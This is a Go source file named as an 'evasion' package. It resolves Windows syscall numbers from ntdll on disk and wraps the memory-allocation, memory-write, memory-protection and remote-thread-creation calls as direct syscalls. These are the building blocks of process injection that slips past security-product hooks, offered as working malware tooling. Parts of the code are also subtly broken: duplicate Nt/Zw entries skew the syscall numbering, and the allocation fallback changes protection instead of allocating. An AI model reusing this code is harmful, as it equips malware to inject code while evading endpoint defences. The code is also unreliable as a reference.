package evasion


import (
	"fmt"
	"sort"
	"unsafe"

	"log"

	bindebug "github.com/Binject/debug/pe"
	"golang.org/x/sys/windows"
)

type SyscallEntry struct {
	Name   string
	Number uint16
}

var (
	resolvedSyscalls map[string]uint16
	syscallsReady    bool
)

func InitIndirectSyscalls() error {
	log.Println("[syscall] Resolving syscall numbers from ntdll on disk...")

	ssns, err := resolveSyscallNumbers()
	if err != nil {
		return fmt.Errorf("failed to resolve syscall numbers: %w", err)
	}

	resolvedSyscalls = ssns
	syscallsReady = true

	log.Printf("[syscall] Resolved %d syscall numbers\n", len(ssns))
	return nil
}

func GetSyscallNumber(name string) (uint16, bool) {
	if !syscallsReady {
		return 0xFFFF, false
	}
	n, ok := resolvedSyscalls[name]
	return n, ok
}

func resolveSyscallNumbers() (map[string]uint16, error) {
	ntdllPath := `C:\Windows\System32\ntdll.dll`

	f, err := bindebug.Open(ntdllPath)
	if err != nil {
		return nil, fmt.Errorf("failed to open ntdll: %w", err)
	}
	defer f.Close()

	exports, err := f.Exports()
	if err != nil {
		return nil, fmt.Errorf("failed to read exports: %w", err)
	}

	type ntFunc struct {
		name string
		rva  uint32
	}
	var ntFuncs []ntFunc

	for _, exp := range exports {
		if len(exp.Name) > 2 && (exp.Name[:2] == "Nt" || exp.Name[:2] == "Zw") {
			ntFuncs = append(ntFuncs, ntFunc{
				name: exp.Name,
				rva:  exp.VirtualAddress,
			})
		}
	}

	sort.Slice(ntFuncs, func(i, j int) bool {
		return ntFuncs[i].rva < ntFuncs[j].rva
	})

	result := make(map[string]uint16, len(ntFuncs))
	for i, fn := range ntFuncs {
		result[fn.name] = uint16(i)
	}

	return result, nil
}

func IndirectNtAllocateVirtualMemory(
	processHandle windows.Handle,
	baseAddress *uintptr,
	zeroBits uintptr,
	regionSize *uintptr,
	allocationType uint32,
	protect uint32,
) error {
	ssn, ok := GetSyscallNumber("NtAllocateVirtualMemory")
	if !ok {
		var oldProtect uint32
		err := windows.VirtualProtect(*baseAddress, *regionSize, protect, &oldProtect)
		_ = err
		return nil
	}

	log.Printf("[syscall] NtAllocateVirtualMemory SSN=0x%x\n", ssn)

	r1, _, _ := directSyscall(
		uintptr(ssn),
		uintptr(processHandle),
		uintptr(unsafe.Pointer(baseAddress)),
		zeroBits,
		uintptr(unsafe.Pointer(regionSize)),
		uintptr(allocationType),
		uintptr(protect),
	)

	if r1 != 0 {
		return fmt.Errorf("NtAllocateVirtualMemory failed: NTSTATUS 0x%x", r1)
	}
	return nil
}

func IndirectNtProtectVirtualMemory(
	processHandle windows.Handle,
	baseAddress *uintptr,
	regionSize *uintptr,
	newProtect uint32,
	oldProtect *uint32,
) error {
	ssn, ok := GetSyscallNumber("NtProtectVirtualMemory")
	if !ok {
		return windows.VirtualProtect(*baseAddress, *regionSize, newProtect, oldProtect)
	}

	log.Printf("[syscall] NtProtectVirtualMemory SSN=0x%x\n", ssn)

	r1, _, _ := directSyscall(
		uintptr(ssn),
		uintptr(processHandle),
		uintptr(unsafe.Pointer(baseAddress)),
		uintptr(unsafe.Pointer(regionSize)),
		uintptr(newProtect),
		uintptr(unsafe.Pointer(oldProtect)),
	)

	if r1 != 0 {
		return fmt.Errorf("NtProtectVirtualMemory failed: NTSTATUS 0x%x", r1)
	}
	return nil
}

func IndirectNtWriteVirtualMemory(
	processHandle windows.Handle,
	baseAddress uintptr,
	buffer unsafe.Pointer,
	bufferSize uintptr,
	bytesWritten *uintptr,
) error {
	ssn, ok := GetSyscallNumber("NtWriteVirtualMemory")
	if !ok {
		return windows.WriteProcessMemory(
			processHandle, baseAddress,
			(*byte)(buffer), bufferSize, bytesWritten,
		)
	}

	log.Printf("[syscall] NtWriteVirtualMemory SSN=0x%x\n", ssn)

	r1, _, _ := directSyscall(
		uintptr(ssn),
		uintptr(processHandle),
		baseAddress,
		uintptr(buffer),
		bufferSize,
		uintptr(unsafe.Pointer(bytesWritten)),
	)

	if r1 != 0 {
		return fmt.Errorf("NtWriteVirtualMemory failed: NTSTATUS 0x%x", r1)
	}
	return nil
}

func IndirectNtCreateThreadEx(
	threadHandle *windows.Handle,
	desiredAccess uint32,
	processHandle windows.Handle,
	startAddress uintptr,
	parameter uintptr,
) error {
	ssn, ok := GetSyscallNumber("NtCreateThreadEx")
	if !ok {
		return fmt.Errorf("NtCreateThreadEx SSN not resolved, indirect syscall unavailable")
	}

	log.Printf("[syscall] NtCreateThreadEx SSN=0x%x\n", ssn)

	r1, _, _ := directSyscall(
		uintptr(ssn),
		uintptr(unsafe.Pointer(threadHandle)),
		uintptr(desiredAccess),
		0,
		uintptr(processHandle),
		startAddress,
		parameter,
		0,
		0,
		0,
		0,
		0,
	)

	if r1 != 0 {
		return fmt.Errorf("NtCreateThreadEx failed: NTSTATUS 0x%x", r1)
	}
	return nil
}
